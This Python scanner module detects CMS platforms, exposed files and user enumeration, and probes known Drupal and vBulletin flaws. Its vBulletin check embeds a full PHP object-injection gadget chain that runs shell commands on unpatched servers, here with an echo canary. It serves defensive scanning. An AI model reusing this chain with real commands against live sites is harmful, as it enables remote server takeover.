"""CMS check packs (Reconix proof-only pack): WordPress, Joomla, Drupal,
vBulletin.

HONESTY RULE, enforced structurally: a version number alone NEVER
becomes a ctx.findings vulnerability. Version claims and plugin/theme
enumeration live ONLY in the returned summary dict as items with
"kind": "advisory", so the report layer can render them separately
from findings. Only PROVEN items reach ctx.findings:

  * an exposed file that is actually reachable with real content
    (config WITH secrets -> Critical; readme/license -> Low)
  * user enumeration that actually returns user data (REST JSON list
    or an author-archive redirect carrying a username)
  * login username enumeration PROVEN by an error-message differential
    (known user -> bad-password error, unknown user -> unknown-user
    error, same wrong password)
  * XML-RPC actually answering as an XML-RPC server -> Low

Detection inputs: generator tags, readme/changelog files, asset
version strings, HTML/asset references, and a small curated set of
common plugin/theme paths. Stdlib only.

Integration entry point: cms_scan(ctx, base, pages=None).
"""
import base64
import json
import re
import secrets
import urllib.parse

WP_PLUGINS = ("akismet", "contact-form-7", "woocommerce", "jetpack",
              "wordfence", "elementor", "yoast", "all-in-one-seo-pack",
              "wpforms-lite", "really-simple-ssl", "updraftplus",
              "w3-total-cache")
WP_THEMES = ("twentytwentyfour", "twentytwentythree", "twentytwentytwo",
             "astra", "oceanwp", "generatepress", "divi", "avada")

LOGIN_PATHS = {"wordpress": "/wp-login.php",
               "joomla": "/administrator/",
               "drupal": "/user/login"}

EXPOSED_FILES = {
    "wordpress": (("/readme.html", "readme"), ("/license.txt", "license"),
                  ("/wp-config.php", "config"), ("/xmlrpc.php", "xmlrpc")),
    "joomla": (("/README.txt", "readme"), ("/LICENSE.txt", "license"),
               ("/configuration.php", "config"),
               ("/administrator/manifests/files/joomla.xml", "manifest")),
    "drupal": (("/core/CHANGELOG.txt", "changelog"),
               ("/LICENSE.txt", "license"),
               ("/core/INSTALL.txt", "readme"),
               ("/sites/default/settings.php", "config")),
}

# Bare "password" is not secret material — any page mentioning the
# word served at a config path used to become a Critical.
SECRET_MARKERS = ("DB_PASSWORD", "DB_USER", "define(", "$databases",
                  "hash_salt", "$dbpass", "public $password",
                  "database password")

# Content that proves an exposed info file is the real file, not the
# app's soft-404 / SPA shell wearing a 200 (bait-server false positive:
# readme.html + license.txt Low findings on a site with no CMS at all).
_INFO_MARKERS = {
    ("wordpress", "readme"): ("wordpress",),
    ("wordpress", "license"): ("wordpress", "gpl", "gnu general"),
    ("joomla", "readme"): ("joomla",),
    ("joomla", "license"): ("gnu general", "gpl", "joomla"),
    ("joomla", "manifest"): ("<extension", "joomla", "<version>"),
    ("drupal", "changelog"): ("drupal",),
    ("drupal", "license"): ("gnu general", "gpl", "drupal"),
    ("drupal", "readme"): ("drupal",),
}


# ------------------------------------------------------------- detection

def detect_cms_from_text(body, headers=None):
    """Pure detection from one page body (+ optional headers dict).
    Returns (cms, confidence, signals) with cms in
    wordpress|joomla|drupal|vbulletin|''."""
    body = body or ""
    signals = []
    if re.search(r"wp-content|wp-includes|wp-json|/wp-login", body):
        signals.append("wp-content/wp-includes/wp-json reference")
    m = re.search(r'<meta[^>]+name=["\']generator["\'][^>]+content='
                  r'["\']([^"\']+)["\']', body, re.I)
    if m:
        signals.append(f"generator: {m.group(1)}")
        gen = m.group(1).lower()
        if "wordpress" in gen:
            return "wordpress", "high", signals
        if "joomla" in gen:
            return "joomla", "high", signals
        if "drupal" in gen:
            return "drupal", "high", signals
        if "vbulletin" in gen:
            return "vbulletin", "high", signals
    if re.search(r"/media/system/js|com_content|option=com_", body):
        signals.append("Joomla media/component reference")
        return "joomla", "medium", signals
    if re.search(r"/sites/default/files|Drupal\.settings|drupal\.js",
                 body):
        signals.append("Drupal sites/settings reference")
        return "drupal", "medium", signals
    if re.search(r"powered by vbulletin|clientscript/vbulletin|"
                 r"vbulletin-core\.js", body, re.I):
        signals.append("vBulletin reference")
        return "vbulletin", "medium", signals
    if signals:
        return "wordpress", "medium", signals
    return "", "none", signals


def extract_wp_assets(body):
    """(plugins, themes) referenced in HTML/asset URLs."""
    body = body or ""
    plugins = sorted(set(re.findall(
        r"wp-content/plugins/([^/\"'?\s]+)", body)))
    themes = sorted(set(re.findall(
        r"wp-content/themes/([^/\"'?\s]+)", body)))
    return plugins, themes


def extract_joomla_components(body):
    body = body or ""
    return sorted(set(re.findall(r"com_([a-z0-9_]+)", body)))


def extract_drupal_modules(body):
    body = body or ""
    mods = set(re.findall(r"modules/(?:contrib/)?([^/\"'?\s]+)", body))
    mods |= set(re.findall(r"sites/all/modules/[^/]+/([^/\"'?\s]+)", body))
    return sorted(mods)


def _version_from_generator(body):
    m = re.search(r'<meta[^>]+name=["\']generator["\'][^>]+content='
                  r'["\'](?:WordPress|Joomla!|Drupal|vBulletin)'
                  r'\s+([0-9][0-9a-zA-Z.\-]*)'
                  r'["\']', body or "", re.I)
    return m.group(1) if m else None


def _version_from_asset_strings(body):
    """Most common ?ver=X.Y on wp-includes / core asset URLs."""
    vers = re.findall(r"(?:wp-includes|wp-content|core|sites)[^\"'\s]*"
                      r"[?&]ver=([0-9][0-9a-zA-Z.\-]*)", body or "")
    if not vers:
        return None
    return max(set(vers), key=vers.count)


def detect_version(ctx, base, cms):
    """Version detection only. Returns {version, source, evidence} or
    None. Callers must treat this as ADVISORY, never as a finding."""
    parts = urllib.parse.urlsplit(base)
    root = f"{parts.scheme}://{parts.netloc}"
    home = ctx.client.fetch(base)
    v = _version_from_generator(home.body)
    if v:
        return {"version": v, "source": base,
                "evidence": f"generator tag reports version {v}"}
    v = _version_from_asset_strings(home.body)
    if v:
        return {"version": v, "source": base,
                "evidence": f"asset ?ver={v} on page assets"}
    probes = {"wordpress": [("/readme.html",
                             r"Version\s+([0-9][0-9a-zA-Z.\-]*)")],
              "joomla": [("/administrator/manifests/files/joomla.xml",
                          r"<version>([^<]+)</version>"),
                         ("/README.txt", r"Joomla!\s+([0-9][0-9a-zA-Z.\-]*)")],
              "drupal": [("/core/CHANGELOG.txt",
                          r"Drupal\s+([0-9][0-9a-zA-Z.\-]*)")]}.get(cms, [])
    for path, pattern in probes:
        r = ctx.client.fetch(root + path)
        if r.status == 200 and r.body:
            m = re.search(pattern, r.body)
            if m:
                return {"version": m.group(1).strip(),
                        "source": root + path,
                        "evidence": (r.body or "")[:200]}
    return None


# ------------------------------------------------------------ enumeration

def enumerate_plugins_themes(ctx, base, cms, pages=None):
    """Plugins/themes from HTML/asset references, plus a small curated
    set of common-path readme probes (200 + plugin content required).
    Returns (plugins, themes_or_components) — enumeration only."""
    plugins, themes = set(), set()
    for _u, r in (pages or []):
        body = r.body or ""
        if cms == "wordpress":
            p, t = extract_wp_assets(body)
            plugins |= set(p)
            themes |= set(t)
        elif cms == "joomla":
            plugins |= set(extract_joomla_components(body))
        elif cms == "drupal":
            plugins |= set(extract_drupal_modules(body))
    if cms == "wordpress" and not ctx.stop.is_set():
        parts = urllib.parse.urlsplit(base)
        root = f"{parts.scheme}://{parts.netloc}"
        for name in WP_PLUGINS:
            r = ctx.client.fetch(
                f"{root}/wp-content/plugins/{name}/readme.txt")
            if r.status == 200 and r.body and (
                    "Stable tag" in r.body or name.replace("-", " ") in
                    r.body.lower() or "===" in r.body[:200]):
                plugins.add(name)
        for name in WP_THEMES:
            r = ctx.client.fetch(
                f"{root}/wp-content/themes/{name}/style.css")
            if r.status == 200 and r.body and "Theme Name" in r.body:
                themes.add(name)
    return sorted(plugins), sorted(themes)


# ------------------------------------------------------------ proven items

def exposed_files_check(ctx, base, cms):
    """Reachable exposed files. Config counts ONLY when its body
    actually carries secret markers; a 403/empty PHP file is not a
    finding. Returns the list of reachable-file records."""
    parts = urllib.parse.urlsplit(base)
    root = f"{parts.scheme}://{parts.netloc}"
    reachable = []
    for path, kind in EXPOSED_FILES.get(cms, ()):
        if ctx.stop.is_set():
            break
        url = root + path
        r = ctx.client.fetch(url)
        if r.status != 200 or not (r.body or "").strip():
            continue
        _cal = getattr(ctx, "calibrator", None)
        if _cal is not None and _cal.is_soft404(r):
            continue  # the not-found page wearing a 200 is not a file
        rec = {"path": path, "kind": kind, "url": url}
        reachable.append(rec)
        if kind == "config":
            if any(m in r.body for m in SECRET_MARKERS):
                ctx.findings.add(
                    "Critical", "CMS Configuration File Exposed", url,
                    "A CMS configuration file is publicly readable AND "
                    "contains secret material — credentials/salts in the "
                    "response body prove exposure, not just reachability.",
                    proof=(r.body or "")[:300], resp=r, cwe="CWE-200")
            continue  # config without secrets: recorded, not a finding
        if kind == "xmlrpc":
            if "xml-rpc" in r.body.lower() or "XML-RPC" in r.body:
                ctx.findings.add(
                    "Low", "WordPress XML-RPC Enabled", url,
                    "xmlrpc.php answers as an XML-RPC server. It enables "
                    "brute-force amplification (system.multicall) and "
                    "pingback abuse; disable it if unused.",
                    proof=(r.body or "")[:200], resp=r, cwe="CWE-200")
            continue
        if kind in ("readme", "license", "changelog", "manifest"):
            _markers = _INFO_MARKERS.get((cms, kind), ())
            if _markers and not any(m in r.body.lower()
                                    for m in _markers):
                continue  # right status, wrong content: not this file
            ctx.findings.add(
                "Low", "CMS Information File Exposed", url,
                f"A CMS {kind} file is publicly reachable and discloses "
                "version/build information useful for targeting.",
                proof=(r.body or "")[:200], resp=r, cwe="CWE-200")
    return reachable


def _login_error_class(body):
    low = (body or "").lower()
    if re.search(r"invalid username|unknown username|no such user|"
                 r"user does not exist|invalid user", low):
        return "unknown_user"
    if re.search(r"password.*(incorrect|wrong|invalid)|incorrect password|"
                 r"wrong password", low):
        return "bad_password"
    return "other"


def user_enumeration_check(ctx, base, cms):
    """User enumeration ONLY where it is a real disclosure:
    WordPress REST users JSON, or the ?author=N redirect to a real
    author archive. Returns enumerated usernames."""
    parts = urllib.parse.urlsplit(base)
    root = f"{parts.scheme}://{parts.netloc}"
    users = []
    if cms == "wordpress":
        r = ctx.client.fetch(root + "/wp-json/wp/v2/users")
        try:
            data = json.loads(r.body or "")
        except Exception:
            data = None
        if r.status == 200 and isinstance(data, list) and data:
            slugs = [d.get("slug") for d in data
                     if isinstance(d, dict) and d.get("slug")]
            if slugs:
                users = slugs
                ctx.findings.add(
                    "Medium", "WordPress User Enumeration (REST API)", 
                    root + "/wp-json/wp/v2/users",
                    "The REST users endpoint returns real usernames "
                    "without authentication — usernames for login "
                    "brute-force, handed over in one request.",
                    proof=f"users returned: {', '.join(slugs[:10])}",
                    resp=r, cwe="CWE-200")
                return users
        # Fallback: ?author=1 redirect to /author/<slug>/
        r = ctx.client.fetch(root + "/?author=1")
        loc = ""
        for k, v in r.raw_headers:
            if k.lower() == "location":
                loc = v
        m = re.search(r"/author/([^/]+)/?", loc or "")
        if r.status in (301, 302) and m:
            users = [m.group(1)]
            ctx.findings.add(
                "Medium", "WordPress User Enumeration (author redirect)",
                root + "/?author=1",
                "The ?author=1 redirect exposes a real username in the "
                "author-archive URL — a classic enumeration vector.",
                proof=f"redirect Location: {loc}", resp=r, cwe="CWE-200")
    elif cms == "drupal":
        r = ctx.client.fetch(root + "/jsonapi/user/user")
        try:
            data = json.loads(r.body or "")
        except Exception:
            data = None
        items = (data or {}).get("data") if isinstance(data, dict) else None
        if r.status == 200 and isinstance(items, list) and items:
            names = [i.get("attributes", {}).get("name") for i in items
                     if isinstance(i, dict)]
            names = [n for n in names if n]
            if names:
                users = names
                ctx.findings.add(
                    "Medium", "Drupal User Enumeration (JSON:API)", 
                    root + "/jsonapi/user/user",
                    "The JSON:API users collection returns real "
                    "usernames without authentication.",
                    proof=f"users returned: {', '.join(names[:10])}",
                    resp=r, cwe="CWE-200")
    return users


def login_hardening_check(ctx, base, cms, known_users=None):
    """Login-page signals (advisory dict) + a PROVEN login username
    enumeration via error differential, only when a known username
    and an unknown username give different error classes for the
    same wrong password. Returns the signals dict."""
    parts = urllib.parse.urlsplit(base)
    root = f"{parts.scheme}://{parts.netloc}"
    login_url = root + LOGIN_PATHS.get(cms, "/login")
    r = ctx.client.fetch(login_url)
    body = r.body or ""
    signals = {"login_url": login_url, "reachable": r.status == 200,
               "has_form": "<form" in body.lower(),
               "has_captcha": bool(re.search(
                   r"recaptcha|hcaptcha|turnstile", body, re.I)),
               "has_2fa_hint": bool(re.search(
                   r"two.factor|2fa|authenticator", body, re.I))}
    if signals["has_form"] and known_users:
        known = known_users[0]
        rk = ctx.client.fetch(login_url, method="POST",
                              data={"log": known, "pwd": "reconix-wrong-7391",
                                    "username": known,
                                    "password": "reconix-wrong-7391"})
        ru = ctx.client.fetch(login_url, method="POST",
                              data={"log": "reconix-no-such-user-7391",
                                    "pwd": "reconix-wrong-7391",
                                    "username": "reconix-no-such-user-7391",
                                    "password": "reconix-wrong-7391"})
        ck, cu = _login_error_class(rk.body), _login_error_class(ru.body)
        signals["login_error_differential"] = (ck, cu)
        if ck == "bad_password" and cu == "unknown_user":
            ctx.findings.add(
                "Medium", "Login Username Enumeration (error differential)",
                login_url,
                "Login errors distinguish a valid username (bad-password "
                "error) from an invalid one (unknown-user error) for the "
                "same wrong password — usernames can be confirmed one "
                "by one.",
                proof=f"known user '{known}' -> bad-password error; "
                      f"unknown user -> unknown-user error",
                param="log", resp=rk, cwe="CWE-200")
    return signals


# ------------------------------------------------------------- entry point

# ------------------------------------------------- Drupal installer (4.6)

# Drupal installer access bypass (CVE-2026-136716, SA-CORE-2026-019,
# CVSS 9.8, CISA KEV 27 Nov 2026, exploited in the wild): sites left in
# unusual or incomplete install states stay open to site takeover
# through the installer — including production sites — even after the
# SA-CORE-2026-017 fix. The vulnerable state (install_task != "done")
# is invisible in the admin UI, and a site already compromised may no
# longer show it. The observable proof from outside is the installer
# itself answering an unauthenticated GET with its setup steps.
_INSTALLER_MARKERS = (
    r"select an installation profile", r"set up database",
    r"configure site", r"verify requirements", r"drupal installation")
_INSTALLER_PATHS = ("/core/install.php", "/install.php")


def _parse_drupal_version(text):
    """Version string -> (major, minor, patch) or None."""
    m = re.search(r"(\d+)\.(\d+)(?:\.(\d+))?", (text or "").strip())
    if not m:
        return None
    try:
        return (int(m.group(1)), int(m.group(2)),
                int(m.group(3) or 0))
    except ValueError:
        return None


def _drupal_installer_fixed(version):
    """True when a known Drupal version carries the SA-CORE-2026-019
    fix (10.6.23 / 11.3.23 / 11.4.14). An unknown version is NOT
    treated as fixed — the installer UI itself is the proof."""
    if version is None:
        return False
    if version >= (11, 4, 14):
        return True
    if (11, 3, 23) <= version < (11, 4, 0):
        return True
    if (10, 6, 23) <= version < (11, 0, 0):
        return True
    return False


def drupal_installer_check(ctx, base, cms, version=None):
    """Drupal installer exposed (CVE-2026-136716). Never raises.

    Only runs when the site was fingerprinted as Drupal. Two read-only
    GETs (/core/install.php, then /install.php for Drupal 7); nothing
    is ever submitted — the installer is only ever LOOKED at. A
    finding needs the live installer UI (profile/database/site setup
    steps), never a bare 200 or the word "Drupal" alone: a healthy
    installed site redirects the installer to the front page or
    answers "already installed", and neither body carries those steps.
    If the Drupal version is known and patched, no finding (the bypass
    is fixed); if the version is unknown, the installer UI itself is
    the proof of the vulnerable state.
    """
    if cms != "drupal":
        return
    F = ctx.findings
    parts = urllib.parse.urlsplit(base or "")
    root = f"{parts.scheme}://{parts.netloc}"
    if not parts.netloc:
        return
    ver = None
    if version:
        ver = _parse_drupal_version(version.get("version") or "")
    if _drupal_installer_fixed(ver):
        return
    for path in _INSTALLER_PATHS:
        if ctx.stop.is_set():
            return
        try:
            r = ctx.client.fetch(root + path)
        except Exception:
            continue
        if r.status != 200 or not r.body:
            continue
        low = (r.body or "").lower()
        if "already installed" in low:
            continue
        marker = None
        for pat in _INSTALLER_MARKERS:
            m = re.search(pat, low)
            if m:
                marker = m.group(0)
                break
        if not marker:
            continue
        F.add("Critical",
              "Drupal Installer Exposed — Site Takeover "
              "(CVE-2026-136716)",
              root + path,
              "The Drupal installer is reachable and shows its setup "
              "steps to anyone, no login needed — this site is in an "
              "unusual or incomplete install state. An attacker can "
              "run the installer again and replace the main admin "
              "account (user 1), taking over the whole site "
              "(CVE-2026-136716, CVSS 9.8, actively exploited — CISA "
              "KEV, federal due date 30 Nov 2026). Update Drupal to "
              "10.6.24, 11.4.15, 11.5.1 or 12.0.1 (or newer), run "
              "update.php, "
              "and block remote access to install.php on every live "
              "site. "
              f"Evidence: installer step shown: '{marker}'.",
              proof=f"GET {path} returned 200 with installer step: "
                    f"'{marker}'",
              confidence="Confirmed",
              cwe="CWE-754",
              dedupe_key=("cve", "CVE-2026-136716", "installer"))
        return  # one finding per site; the second path adds nothing


# ------------------------------------------- Drupal JSON:API (4.9)

# Drupal core JSON:API access bypass (CVE-2026-154269,
# SA-CORE-2026-020, Critical 17/25, exploited in the wild, CISA KEV
# 2026-12-17): the JSON:API module does not sufficiently check access
# to restricted data, so an anonymous visitor can learn values from
# entities they cannot view. Only sites with the JSON:API module
# enabled are affected. Fixed 2026-12-16 in 10.6.24 (one-off for
# end-of-life Drupal 10), 11.4.15, 11.5.1 and 12.0.1; Drupal 8/9 and
# 11.0-11.3 get no fix and must move to a supported release.
# Proving the data leak itself would mean reading restricted
# entities, so this check proves the two observable halves instead:
# a disclosed core version inside the affected ranges AND the
# JSON:API entry point actually answering anonymously with a real
# JSON:API document (a random control path must not answer the
# same way, so a catch-all never flags). An unknown version is
# never claimed.


def _drupal_jsonapi_affected(version):
    """True when a known Drupal version tuple is in the
    CVE-2026-154269 affected ranges."""
    if version is None:
        return False
    major = version[0]
    if major in (8, 9):
        return True
    if major == 10:
        return version < (10, 6, 24)
    if major == 11:
        return version < (11, 4, 15) or (11, 5, 0) <= version < (11, 5, 1)
    if major == 12:
        return version < (12, 0, 1)
    return False


def _is_jsonapi_document(resp):
    """True when a response is a real JSON:API document: JSON body
    with data/links/meta AND a JSON:API marker (the vendor media
    type, a jsonapi member, or self links under /jsonapi)."""
    if resp is None or resp.status != 200 or not resp.body:
        return False
    try:
        data = json.loads(resp.body)
    except Exception:
        return False
    if not isinstance(data, dict):
        return False
    if not any(k in data for k in ("data", "links", "meta")):
        return False
    ctype = (resp.header("content-type") or "").lower()
    if "vnd.api+json" in ctype or "jsonapi" in data:
        return True
    links = data.get("links")
    if isinstance(links, dict):
        for v in links.values():
            href = v.get("href") if isinstance(v, dict) else v
            if isinstance(href, str) and "/jsonapi" in href:
                return True
    return False


def drupal_jsonapi_check(ctx, base, cms, version=None):
    """Drupal JSON:API access-bypass exposure (CVE-2026-154269).
    Never raises; two read-only GETs at most."""
    if cms != "drupal":
        return
    parts = urllib.parse.urlsplit(base or "")
    root = f"{parts.scheme}://{parts.netloc}"
    if not parts.netloc:
        return
    ver = None
    if version:
        ver = _parse_drupal_version(version.get("version") or "")
    if not _drupal_jsonapi_affected(ver):
        return
    try:
        r = ctx.client.fetch(
            root + "/jsonapi",
            headers={"Accept": "application/vnd.api+json"})
    except Exception:
        return
    if not _is_jsonapi_document(r):
        return
    # Control: a random sibling must not answer as JSON:API too.
    try:
        ctrl = ctx.client.fetch(
            root + "/jsonapi-reconix-control-" + secrets.token_hex(4),
            headers={"Accept": "application/vnd.api+json"})
    except Exception:
        ctrl = None
    if _is_jsonapi_document(ctrl):
        return
    ver_txt = ".".join(map(str, ver))
    ctx.findings.add(
        "High",
        "Drupal JSON:API Access Bypass Exposure (CVE-2026-154269)",
        root + "/jsonapi",
        f"This site runs Drupal {ver_txt} with the JSON:API module "
        "answering anonymous visitors. That combination carries "
        "CVE-2026-154269 (SA-CORE-2026-020, Critical, exploited in "
        "the wild — CISA KEV 17 Dec 2026): JSON:API does not "
        "sufficiently check access to restricted data, so a visitor "
        "with no account can learn values from content they cannot "
        "view. The restricted data itself was not read by this "
        "check; the proven facts are the affected version and the "
        "reachable JSON:API. Update Drupal core to 10.6.24, "
        "11.4.15, 11.5.1 or 12.0.1 (for your branch; Drupal 8/9 and "
        "11.0-11.3 must move to a supported release), or uninstall "
        "the JSON:API module until you can. "
        f"Evidence: version {ver_txt} disclosed; GET /jsonapi -> "
        "200 JSON:API document; control path did not answer as "
        "JSON:API.",
        proof=f"Drupal {ver_txt} (affected range) + GET /jsonapi "
              "200 JSON:API document, control path clean",
        confidence="Confirmed (JSON:API reachable + affected version)",
        cwe="CWE-862",
        dedupe_key=("cve", "CVE-2026-154269", "jsonapi"))


# ------------------------------------------------ vBulletin RCE (4.7)

# vBulletin unauthenticated RCE ("vBulletin2Shell", CVE-2026-137330,
# CVSS 3.1 9.8 / 4.0 9.3, disclosed 1 Dec 2026 by Duarte Santos, fixed
# 19 Nov 2026 in 6.2.2 / 6.2.3 / 6.2.4 Patch Level 1): PHP object
# injection (CWE-502) in BBCode attachment settings — a guest POST to
# /ajax/render/contententry_editor reaches unserialize() in
# includes/vb5/template/bbcode.php with no class restriction, and the
# bundled Guzzle classes turn the crafted object into shell_exec().
# The version banner CANNOT tell a patched build from an unpatched one
# (the generator tag shows no patch level), so a version match alone is
# never a finding here. The proof is a harmless canary command
# (echo <random token>): on an unpatched install the server runs it and
# returns the output base64-encoded inside an "Undefined constant"
# error in the JSON reply; on a patched install unserialize() refuses
# objects and nothing runs. The payload below is the published PoC
# with only the command string replaced — verified byte-for-byte
# against the researcher's write-up (vbulletin2shell.com) in the
# test suite.
_VB_PAYLOAD_TEMPLATE = (
    'a:2:{i:0;O:32:"vB_Mail_Transport_PhpMailer_Smtp":0:{}'
    'i:1;O:31:"GuzzleHttp\\Cookie\\FileCookieJar":4:{'
    's:36:"\x00GuzzleHttp\\Cookie\\CookieJar\x00cookies";a:0:{}'
    's:39:"\x00GuzzleHttp\\Cookie\\CookieJar\x00strictMode";b:0;'
    's:41:"\x00GuzzleHttp\\Cookie\\FileCookieJar\x00filename";'
    'O:26:"GuzzleHttp\\Psr7\\PumpStream":5:{'
    's:34:"\x00GuzzleHttp\\Psr7\\PumpStream\x00source";a:2:{'
    'i:0;O:23:"GuzzleHttp\\HandlerStack":3:{'
    's:32:"\x00GuzzleHttp\\HandlerStack\x00handler";s:@@LEN@@:"@@CMD@@";'
    's:30:"\x00GuzzleHttp\\HandlerStack\x00stack";a:3:{'
    'i:0;a:1:{i:0;s:8:"constant";}'
    'i:1;a:1:{i:0;s:13:"base64_encode";}'
    'i:2;a:1:{i:0;s:10:"shell_exec";}}'
    's:31:"\x00GuzzleHttp\\HandlerStack\x00cached";N;}'
    'i:1;s:7:"resolve";}'
    's:32:"\x00GuzzleHttp\\Psr7\\PumpStream\x00size";N;'
    's:35:"\x00GuzzleHttp\\Psr7\\PumpStream\x00tellPos";i:0;'
    's:36:"\x00GuzzleHttp\\Psr7\\PumpStream\x00metadata";N;'
    's:34:"\x00GuzzleHttp\\Psr7\\PumpStream\x00buffer";'
    'O:28:"GuzzleHttp\\Psr7\\BufferStream":2:{'
    's:33:"\x00GuzzleHttp\\Psr7\\BufferStream\x00hwm";i:16384;'
    's:36:"\x00GuzzleHttp\\Psr7\\BufferStream\x00buffer";s:0:"";}}'
    's:52:"\x00GuzzleHttp\\Cookie\\FileCookieJar\x00storeSessionCookies";'
    'b:0;}}')
_VB_ERROR_RE = re.compile(r'Undefined constant\s+\\?"([A-Za-z0-9+/=]+)\\?"')


def _vbulletin_payload(cmd):
    """The published vBulletin2Shell gadget chain with `cmd` as the
    command the chain runs. `cmd` is ASCII (echo + canary), so the PHP
    serialized length is its plain length. Plain .replace() — the
    payload is full of braces, so str.format() would choke on them."""
    return _VB_PAYLOAD_TEMPLATE.replace("@@LEN@@", str(len(cmd))).replace(
        "@@CMD@@", cmd)


def _vbulletin_canary_proof(body, canary):
    """The base64 token from the response, but ONLY when it decodes to
    exactly the canary (echo adds a trailing newline). A server that
    merely reflects the request, or that ran a different command, can
    never produce this value. Returns the token or None."""
    for m in _VB_ERROR_RE.finditer(body or ""):
        try:
            decoded = base64.b64decode(m.group(1), validate=True)
            decoded = decoded.decode("utf-8", errors="replace")
        except Exception:
            continue
        if decoded == canary or decoded == canary + "\n":
            return m.group(1)
    return None


def vbulletin_rce_check(ctx, base, cms, version=None):
    """vBulletin unauthenticated RCE (CVE-2026-137330). Never raises.

    Only runs when the site was fingerprinted as vBulletin. One
    unauthenticated POST to /ajax/render/contententry_editor carrying
    the published gadget chain with a harmless canary command
    (echo <random token>): the command has no side effects — it prints
    one random word and nothing else. A finding needs that exact word
    back from the server, base64-decoded from the "Undefined constant"
    error. A patched install, a non-vBulletin site, or a missing
    endpoint returns an ordinary page and never flags. The two sibling
    flaws from the same patch (CVE-2026-137328 / CVE-2026-137329,
    private-message and search disclosure) are NOT probed: proving
    them would mean reading other users' private messages.
    """
    if cms != "vbulletin":
        return
    F = ctx.findings
    parts = urllib.parse.urlsplit(base or "")
    root = f"{parts.scheme}://{parts.netloc}"
    if not parts.netloc:
        return
    canary = "RXPR0VB" + secrets.token_hex(3).upper()
    payload = _vbulletin_payload(f"echo {canary}")
    url = root + "/ajax/render/contententry_editor"
    try:
        r = ctx.client.fetch(
            url, method="POST",
            data={"editPost": "1",
                  "conversation[rawtext]": "[ATTACH=CONFIG]n1[/ATTACH]",
                  "conversation[attachments][0][nodeid]": "1",
                  "conversation[attachments][0][settings]": payload},
            headers={"X-Requested-With": "XMLHttpRequest"})
    except Exception:
        return
    token = _vbulletin_canary_proof(r.body, canary)
    if not token:
        return
    ver = ""
    if version:
        ver = version.get("version") or ""
    F.add("Critical",
          "vBulletin Unauthenticated RCE — PHP Object Injection "
          "(CVE-2026-137330)",
          url,
          "A visitor with no login can run operating-system commands "
          "on this forum server (vBulletin2Shell, CVE-2026-137330, "
          "CVSS 9.8). The proof is a harmless echo command the server "
          "itself ran and returned: the request asked for one random "
          "word and the reply carried exactly that word back, encoded. "
          "Upgrade vBulletin to 6.2.2, 6.2.3 or 6.2.4 Patch Level 1 "
          "(or newer), and until then block POSTs to "
          "/ajax/render/contententry_editor at the WAF. "
          f"Forum version shown: {ver or 'unknown'}.",
          proof=f"POST contententry_editor ran 'echo {canary}' — "
                f"reply carried base64 '{token}' decoding to the canary",
          confidence="Confirmed",
          cwe="CWE-502",
          dedupe_key=("cve", "CVE-2026-137330", "rce"))


def cms_scan(ctx, base, pages=None):
    """Detect the CMS, then run version detection (advisory),
    enumeration (advisory), and the proven weak-spot checks.
    Returns the full summary dict. ADVISORY items in the summary are
    NOT ctx.findings — the report layer must render them separately."""
    if pages is None:
        r = ctx.client.fetch(base)
        pages = [(base, r)]
    home_body = pages[0][1].body if pages else ""
    cms, confidence, signals = detect_cms_from_text(home_body)
    if not cms:
        # Second chance: probe the CMS tell-tale paths directly.
        parts = urllib.parse.urlsplit(base)
        root = f"{parts.scheme}://{parts.netloc}"
        # A bare 200 proves nothing on a soft-404 site (every path
        # answers 200 there): the tell-tale page must carry its CMS's
        # own markers and not be the not-found page.
        for probe_path, guess, markers in (
                ("/wp-json/", "wordpress", ("namespaces", "wp/v2")),
                ("/wp-login.php", "wordpress",
                 ("wp-login", "wordpress", "user_login")),
                ("/administrator/", "joomla", ("joomla", "com_login")),
                ("/user/login", "drupal",
                 ("drupal", "user-login-form", "edit-name"))):
            rr = ctx.client.fetch(root + probe_path)
            _cal = getattr(ctx, "calibrator", None)
            if rr.status == 200 and rr.body and \
                    any(m in rr.body.lower() for m in markers) and \
                    not (_cal is not None and _cal.is_soft404(rr)):
                cms, confidence = guess, "low"
                signals.append(f"reachable tell-tale path {probe_path}")
                break
    before = len(ctx.findings.items)
    version = detect_version(ctx, base, cms) if cms else None
    plugins, themes = enumerate_plugins_themes(ctx, base, cms, pages) \
        if cms else ([], [])
    exposed = exposed_files_check(ctx, base, cms) if cms else []
    users = user_enumeration_check(ctx, base, cms) if cms else []
    login_signals = login_hardening_check(ctx, base, cms, users) \
        if cms else {}
    # Drupal installer exposure (CVE-2026-136716): a PROVEN reachable
    # endpoint, not a version claim — the live installer UI is the
    # proof. Guarded so a probe failure can never lose the summary.
    if cms == "drupal":
        try:
            drupal_installer_check(ctx, base, cms, version)
        except Exception:
            pass
        # Drupal JSON:API access bypass (CVE-2026-154269): affected
        # disclosed version AND JSON:API answering anonymously.
        try:
            drupal_jsonapi_check(ctx, base, cms, version)
        except Exception:
            pass
    # vBulletin unauthenticated RCE (CVE-2026-137330): a PROVEN
    # canary command the server itself ran — never a version claim,
    # because the banner shows no patch level. Guarded the same way.
    if cms == "vbulletin":
        try:
            vbulletin_rce_check(ctx, base, cms, version)
        except Exception:
            pass
    advisories = []
    if version:
        advisories.append({
            "kind": "advisory",
            "title": f"CMS Version Disclosed: {cms} {version['version']}",
            "version": version["version"], "source": version["source"],
            "detail": "Version disclosure only. This is NOT a "
                      "vulnerability finding: it becomes actionable only "
                      "with a proven reachable vulnerable endpoint or "
                      "exposed file. Evidence: "
                      f"{version['evidence'][:200]}"})
    if plugins or themes:
        advisories.append({
            "kind": "advisory",
            "title": "CMS Plugins/Themes Enumerated",
            "plugins": plugins, "themes": themes,
            "detail": "Enumeration only, from HTML/asset references and "
                      "common readme paths. A plugin/theme name alone is "
                      "not a vulnerability."})
    return {"cms": cms, "confidence": confidence, "signals": signals,
            "version": version, "plugins": plugins, "themes": themes,
            "exposed_files": exposed, "users": users,
            "login_signals": login_signals, "advisories": advisories,
            "findings_added": len(ctx.findings.items) - before}
